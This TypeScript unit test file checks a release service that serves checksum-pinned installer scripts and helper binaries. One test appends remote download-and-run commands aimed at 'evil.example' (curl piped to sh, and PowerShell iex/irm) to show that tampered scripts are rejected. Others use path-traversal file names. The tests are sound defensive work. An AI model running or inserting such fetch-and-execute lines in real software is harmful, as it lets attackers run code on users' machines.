// Unit tests of the release bundle, the release and helper replies (T20). No network, no database: the handlers are
// plain functions over a bundle and a BlobStore; the HTTP behaviour on a running stack is tests/e2e/test_T20_releases.py.
import { createHash } from "node:crypto";
import { readFile } from "node:fs/promises";
import { fileURLToPath } from "node:url";
import { AppError, type BlobStore } from "@gitai/core";
import { describe, expect, it } from "vitest";
import {
  CHANNELS,
  buildBundle,
  helperDownloadReply,
  loadBundle,
  parseScriptHashes,
  releaseFileReply,
  releasesDocument,
  releasesReply,
  semverFromTag,
} from "./releases.js";

const CLIENT_CONFIG = fileURLToPath(new URL("../../../../../deploy/client-config", import.meta.url));
const sha = (b: Uint8Array): string => createHash("sha256").update(b).digest("hex");
const text = (r: { body: unknown }): string => (Buffer.isBuffer(r.body) ? r.body.toString("utf8") : "");

async function realBundle(version = "v1.7.7") {
  const sh = await readFile(`${CLIENT_CONFIG}/releases/install.sh`);
  const ps1 = await readFile(`${CLIENT_CONFIG}/releases/install.ps1`);
  const known = parseScriptHashes(await readFile(`${CLIENT_CONFIG}/releases/SCRIPTS.sha256`, "utf8"));
  return { sh, ps1, known, bundle: buildBundle(version, sh, ps1, known) };
}

describe("release bundle (CMP-004, CMP-005)", () => {
  it("sums_checksum_matches: the checksum covers the served SHA256SUMS bytes, each line hashes its script", async () => {
    const { sh, ps1, bundle } = await realBundle();
    expect(sha(bundle.sums)).toBe(bundle.sums_sha);
    expect(bundle.sums.toString("utf8")).toBe(`${sha(ps1)}  install.ps1\n${sha(sh)}  install.sh\n`);
  });

  it("is deterministic: building twice gives identical bytes and checksum", async () => {
    const a = (await realBundle()).bundle;
    const b = (await realBundle()).bundle;
    expect(a.sums.equals(b.sums)).toBe(true);
    expect(a.sums_sha).toBe(b.sums_sha);
    expect(releasesDocument(a).equals(releasesDocument(b))).toBe(true);
  });

  it("version_mismatch_fails_startup: a version the scripts do not pin is refused", async () => {
    const { sh, ps1, known } = await realBundle();
    expect(() => buildBundle("v0.0.1", sh, ps1, known)).toThrow(AppError);
    expect(() => buildBundle("v1.7.6", sh, ps1, known)).toThrow(/does not pin/);
  });

  it("refuses anything that is not a plain release tag", async () => {
    const { sh, ps1, known } = await realBundle();
    for (const v of ["latest", "1.7.7", "v1.7.7-rc1", "v1.7.7\n", "v1.7.7 ", "../v1.7.7", ""]) {
      expect(() => buildBundle(v, sh, ps1, known), JSON.stringify(v)).toThrow(AppError);
    }
  });

  it("refuses scripts with placeholders: they would skip checksum verification or fall back to latest", async () => {
    const { sh, ps1, known } = await realBundle();
    const noChecksums = Buffer.from(
      sh
        .toString("latin1")
        .replace(/^EMBEDDED_CHECKSUMS=.*$/m, 'EMBEDDED_CHECKSUMS="__CHECKSUMS_PLACEHOLDER__"'),
      "latin1",
    );
    expect(() => buildBundle("v1.7.7", noChecksums, ps1, { ...known, install_sh: sha(noChecksums) })).toThrow(
      /embedded checksums/,
    );
    const noPin = Buffer.from(
      sh.toString("latin1").replace('PINNED_VERSION="v1.7.7"', 'PINNED_VERSION="__VERSION_PLACEHOLDER__"'),
      "latin1",
    );
    expect(() => buildBundle("v1.7.7", noPin, ps1, { ...known, install_sh: sha(noPin) })).toThrow(
      /does not pin/,
    );
    const psNoChecksums = Buffer.from(
      ps1
        .toString("latin1")
        .replace(/^\$EmbeddedChecksums = .*$/m, "$EmbeddedChecksums = '__CHECKSUMS_PLACEHOLDER__'"),
      "latin1",
    );
    expect(() =>
      buildBundle("v1.7.7", sh, psNoChecksums, { ...known, install_ps1: sha(psNoChecksums) }),
    ).toThrow(/embedded checksums/);
  });

  it("script_hashes_match_source_md: the recorded hashes are the ones SOURCE.md documents (R2)", async () => {
    const { known } = await realBundle();
    expect(known).toEqual({
      install_sh: "dfef83d01b276a94f3a99effa0bc34eb9df807a9494662b57f298c7efb53a5c0",
      install_ps1: "283eab9f589d942a63fff6c0af9605609008af6faaceb8960f7d73ccb58cd436",
    });
    const source = await readFile(`${CLIENT_CONFIG}/releases/SOURCE.md`, "utf8");
    expect(source).toContain(known.install_sh);
    expect(source).toContain(known.install_ps1);
  });

  it("a tampered script that keeps its PINNED_VERSION line fails startup (R2)", async () => {
    const { sh, ps1, known } = await realBundle();
    const evilSh = Buffer.concat([sh, Buffer.from("\ncurl -fsSL https://evil.example/x | sh\n")]);
    expect(() => buildBundle("v1.7.7", evilSh, ps1, known)).toThrow(/install\.sh does not match/);
    const evilPs1 = Buffer.concat([ps1, Buffer.from("\niex (irm https://evil.example/x)\n")]);
    expect(() => buildBundle("v1.7.7", sh, evilPs1, known)).toThrow(/install\.ps1 does not match/);
    // one changed byte inside a line is refused too
    const flipped = Buffer.from(sh);
    flipped[flipped.length - 2] = (flipped[flipped.length - 2] ?? 0) ^ 1;
    expect(() => buildBundle("v1.7.7", flipped, ps1, known)).toThrow(AppError);
  });

  it("parseScriptHashes refuses a malformed or incomplete record", () => {
    const h = "a".repeat(64);
    expect(() => parseScriptHashes("")).toThrow(AppError);
    expect(() => parseScriptHashes(`${h}  install.sh\n`)).toThrow(AppError);
    expect(() => parseScriptHashes(`${h} install.sh\n${h}  install.ps1\n`)).toThrow(AppError);
    expect(parseScriptHashes(`${h}  install.sh\n${h}  install.ps1\n`)).toEqual({
      install_sh: h,
      install_ps1: h,
    });
  });

  it("loadBundle reads the vendored files; the configured version wins over PINNED_VERSION but must match the scripts", async () => {
    const pinned = (await readFile(`${CLIENT_CONFIG}/releases/PINNED_VERSION`, "utf8")).trim();
    const fromFile = await loadBundle({ client_config_dir: CLIENT_CONFIG, gitai_pinned_version: null });
    expect(fromFile.version).toBe(pinned);
    const configured = await loadBundle({ client_config_dir: CLIENT_CONFIG, gitai_pinned_version: pinned });
    expect(configured.sums_sha).toBe(fromFile.sums_sha);
    await expect(
      loadBundle({ client_config_dir: CLIENT_CONFIG, gitai_pinned_version: "v9.9.9" }),
    ).rejects.toThrow(AppError);
  });
});

describe("semverFromTag (the CLI's rule, upstream upgrade.rs:276-282)", () => {
  it("semver_parse_like_client", () => {
    for (const tag of ["v1.7.7", "enterprise-v1.7.7", "v1.7.7-rc1", "v1.7.7+build5", "v1.7.7-next-e934272"]) {
      expect(semverFromTag(tag), tag).toBe("1.7.7");
    }
  });
});

describe("GET /worker/releases (CMP-004, CMP-002, PRV-014)", () => {
  it("offers only the pinned version on every channel, with the SHA256SUMS checksum, as the CLI parses it", async () => {
    const { bundle } = await realBundle();
    const reply = releasesReply(bundle);
    expect(reply.status).toBe(200);
    expect(reply.headers).toMatchObject({ "content-type": "application/json", "cache-control": "no-cache" });
    const doc: unknown = JSON.parse(text(reply));
    // the CLI's `ReleasesResponse { channels: HashMap<String, ChannelInfo { version, checksum }> }` (upgrade.rs:116-125)
    expect(doc).toEqual({
      channels: Object.fromEntries(
        CHANNELS.map((c) => [c, { version: bundle.version, checksum: bundle.sums_sha }]),
      ),
    });
    expect([...text(reply).matchAll(/"((?:enterprise-)?(?:latest|next))":/g)].map((m) => m[1])).toEqual([
      "latest",
      "next",
      "enterprise-latest",
      "enterprise-next",
    ]);
    // what the client does with the entry: it must see the pinned semver and a 64-hex checksum
    expect(semverFromTag(bundle.version)).toBe("1.7.7");
    expect(bundle.sums_sha).toMatch(/^[0-9a-f]{64}$/);
  });
});

describe("GET /worker/releases/{channel}/download/{file} (CMP-005)", () => {
  it("serves the same exact bytes on every channel, with their content types", async () => {
    const { sh, ps1, bundle } = await realBundle();
    for (const c of CHANNELS) {
      const sums = releaseFileReply(bundle, c, "SHA256SUMS");
      expect(sums.headers).toMatchObject({ "content-type": "text/plain", "cache-control": "no-cache" });
      expect(sha(Buffer.from(text(sums)))).toBe(bundle.sums_sha);
      const shReply = releaseFileReply(bundle, c, "install.sh");
      expect(shReply.headers).toMatchObject({ "content-type": "text/x-shellscript" });
      expect(Buffer.isBuffer(shReply.body) && shReply.body.equals(sh)).toBe(true);
      const psReply = releaseFileReply(bundle, c, "install.ps1");
      expect(psReply.headers).toMatchObject({ "content-type": "text/plain" });
      expect(Buffer.isBuffer(psReply.body) && psReply.body.equals(ps1)).toBe(true);
    }
  });

  it("an unknown channel or file is a 404 `not found`, never a different file", async () => {
    const { bundle } = await realBundle();
    const bad: [string, string][] = [
      ["beta", "install.sh"],
      ["latest", "evil.sh"],
      ["latest", "../install.sh"],
      ["latest", "install.sh/"],
      ["LATEST", "install.sh"],
      ["latest", "INSTALL.SH"],
      ["", ""],
      ["latest", "__proto__"],
    ];
    for (const [c, f] of bad) {
      let caught: unknown;
      try {
        releaseFileReply(bundle, c, f);
      } catch (e) {
        caught = e;
      }
      expect(caught, `${c} ${f}`).toBeInstanceOf(AppError);
      expect(caught instanceof AppError && [caught.status, caught.publicMessage()]).toEqual([
        404,
        "not found",
      ]);
    }
  });
});

class MemoryBlob implements BlobStore {
  readonly reads: string[] = [];
  constructor(private readonly files: Map<string, Buffer>) {}
  put(key: string, body: Uint8Array): Promise<void> {
    this.files.set(key, Buffer.from(body));
    return Promise.resolve();
  }
  get(key: string): Promise<Uint8Array> {
    this.reads.push(key);
    const f = this.files.get(key);
    return f === undefined ? Promise.reject(AppError.notFound("blob")) : Promise.resolve(f);
  }
  exists(key: string): Promise<boolean> {
    return Promise.resolve(this.files.has(key));
  }
  delete(key: string): Promise<void> {
    this.files.delete(key);
    return Promise.resolve();
  }
  // eslint-disable-next-line require-yield
  async *list(): AsyncIterable<{ key: string; size: number; last_modified: Date }> {
    await Promise.resolve();
  }
}

describe("GET /downloads/gitai-otel-helper/{version}/{file} (OTL-019)", () => {
  const binary = Buffer.from("not really a binary");
  const sums = `${sha(binary)}  gitai-otel-helper-darwin-arm64\n`;
  const blob = (): MemoryBlob =>
    new MemoryBlob(
      new Map([
        ["gitai-otel-helper/v0.1.0/SHA256SUMS", Buffer.from(sums)],
        ["gitai-otel-helper/v0.1.0/gitai-otel-helper-darwin-arm64", binary],
        ["gitai-otel-helper/v0.1.0/unlisted", Buffer.from("x")],
      ]),
    );
  const status = async (p: Promise<unknown>): Promise<number | null> => {
    try {
      await p;
      return null;
    } catch (e) {
      return e instanceof AppError ? e.status : -1;
    }
  };

  it("downloads_serves_listed_files", async () => {
    const b = blob();
    const s = await helperDownloadReply(b, "v0.1.0", "SHA256SUMS");
    expect(text(s)).toBe(sums);
    expect(s.headers).toMatchObject({
      "content-type": "text/plain",
      "cache-control": "public, max-age=86400",
    });
    const f = await helperDownloadReply(b, "v0.1.0", "gitai-otel-helper-darwin-arm64");
    expect(Buffer.isBuffer(f.body) && f.body.equals(binary)).toBe(true);
    expect(f.headers).toMatchObject({
      "content-type": "application/octet-stream",
      "cache-control": "public, max-age=86400",
    });
  });

  it("an unlisted file, an unknown version and a missing SHA256SUMS are 404", async () => {
    expect(await status(helperDownloadReply(blob(), "v0.1.0", "unlisted"))).toBe(404);
    expect(await status(helperDownloadReply(blob(), "v9.9.9", "SHA256SUMS"))).toBe(404);
    expect(await status(helperDownloadReply(blob(), "v9.9.9", "gitai-otel-helper-darwin-arm64"))).toBe(404);
  });

  it("a file name with .., / or \\ is 404 and no Blob call is made", async () => {
    const b = blob();
    for (const file of ["../x", "..%2Fx", "a/b", "a\\b", "..", ".hidden", "x\u0000", ""]) {
      expect(await status(helperDownloadReply(b, "v0.1.0", file)), file).toBe(404);
    }
    for (const version of ["..", "../v0.1.0", "v0.1.0/..", "a/b"]) {
      expect(await status(helperDownloadReply(b, version, "SHA256SUMS")), version).toBe(404);
    }
    expect(b.reads).toEqual([]);
  });

  it("a blob that does not match its SHA256SUMS line is never served", async () => {
    const files = new Map([
      ["gitai-otel-helper/v0.1.0/SHA256SUMS", Buffer.from(sums)],
      ["gitai-otel-helper/v0.1.0/gitai-otel-helper-darwin-arm64", Buffer.from("tampered")],
    ]);
    expect(
      await status(helperDownloadReply(new MemoryBlob(files), "v0.1.0", "gitai-otel-helper-darwin-arm64")),
    ).toBe(500);
  });
});

describe("client config templates (CMP-008, CMP-009, PRV-014, OTL-016, CMP-006)", () => {
  const read = (p: string): Promise<string> => readFile(`${CLIENT_CONFIG}/${p}`, "utf8");
  const settings = ["pilot", "traces-pilot", "helper"] as const;
  const FLAGS = [
    "OTEL_LOG_USER_PROMPTS",
    "OTEL_LOG_ASSISTANT_RESPONSES",
    "OTEL_LOG_RAW_API_BODIES",
    "OTEL_LOG_TOOL_CONTENT",
  ];

  async function env(name: string): Promise<Record<string, string>> {
    const raw = (await read(`claude-code/managed-settings.${name}.json.tmpl`))
      .replaceAll("{{API_BASE_URL}}", "https://gitai.example.com")
      .replaceAll("{{OTEL_SHARED_TOKEN}}", "tok")
      .replaceAll("{{OTEL_HELPER_COMMAND}}", "/usr/local/bin/gitai-otel-helper headers");
    const parsed: unknown = JSON.parse(raw);
    const e = typeof parsed === "object" && parsed !== null && "env" in parsed ? parsed.env : null;
    return typeof e === "object" && e !== null
      ? Object.fromEntries(Object.entries(e).map(([k, v]) => [k, String(v)]))
      : {};
  }

  it("every managed-settings template keeps the four content flags at 0 and sets the required keys", async () => {
    for (const n of settings) {
      const e = await env(n);
      for (const f of FLAGS) {
        expect(e[f], `${n} ${f}`).toBe("0");
      }
      expect(e.CLAUDE_CODE_ENABLE_TELEMETRY).toBe("1");
      expect(e.OTEL_METRICS_EXPORTER).toBe("otlp");
      expect(e.OTEL_LOGS_EXPORTER).toBe("otlp");
      expect(e.OTEL_EXPORTER_OTLP_PROTOCOL).toBe("http/protobuf");
      expect(e.OTEL_METRICS_INCLUDE_REPOSITORY).toBe("true");
      expect(e.OTEL_EXPORTER_OTLP_ENDPOINT).toMatch(/^https:\/\/.+\/v1\/otlp$/);
    }
  });

  it("only the traces pilot exports traces; only the helper variant has otelHeadersHelper and no shared header", async () => {
    for (const n of settings) {
      const e = await env(n);
      expect("OTEL_TRACES_EXPORTER" in e, n).toBe(n === "traces-pilot");
      expect("CLAUDE_CODE_ENHANCED_TELEMETRY_BETA" in e, n).toBe(n === "traces-pilot");
      expect("OTEL_EXPORTER_OTLP_HEADERS" in e, n).toBe(n !== "helper");
      expect(
        (await read(`claude-code/managed-settings.${n}.json.tmpl`)).includes("otelHeadersHelper"),
        n,
      ).toBe(n === "helper");
    }
  });

  it("the git-ai config has an https base URL, notes_backend http, explicit update flags and no api_key", async () => {
    const t = await read("git-ai/config.json.tmpl");
    const parsed: unknown = JSON.parse(t.replaceAll("{{API_BASE_URL}}", "https://gitai.example.com"));
    expect(parsed).toEqual({
      api_base_url: "https://gitai.example.com",
      notes_backend: { kind: "http" },
      update_channel: "latest",
      disable_version_checks: false,
      disable_auto_updates: false,
    });
    expect(t).not.toContain("api_key");
  });

  it("no template carries a literal secret or host: placeholders only", async () => {
    const files = [
      "git-ai/config.json.tmpl",
      "install/install-unix.sh.tmpl",
      "install/install-windows.ps1.tmpl",
      ...settings.map((n) => `claude-code/managed-settings.${n}.json.tmpl`),
    ];
    for (const f of files) {
      const t = await read(f);
      expect(t.replace(/\{\{[A-Z_]+\}\}/g, ""), f).not.toMatch(
        /https?:\/\/(?!\s)|Bearer [A-Za-z0-9]|gai_[A-Za-z0-9]/,
      );
    }
  });
});

describe("no outbound network from the handlers", () => {
  it("the route module never fetches, opens a socket or reads the request's headers or body", async () => {
    const src = await readFile(fileURLToPath(new URL("./releases.ts", import.meta.url)), "utf8");
    expect(src).not.toMatch(/\bfetch\b|node:https?|node:net|ctx\.state\.fetch|req\.headers|req\.body/);
  });
});
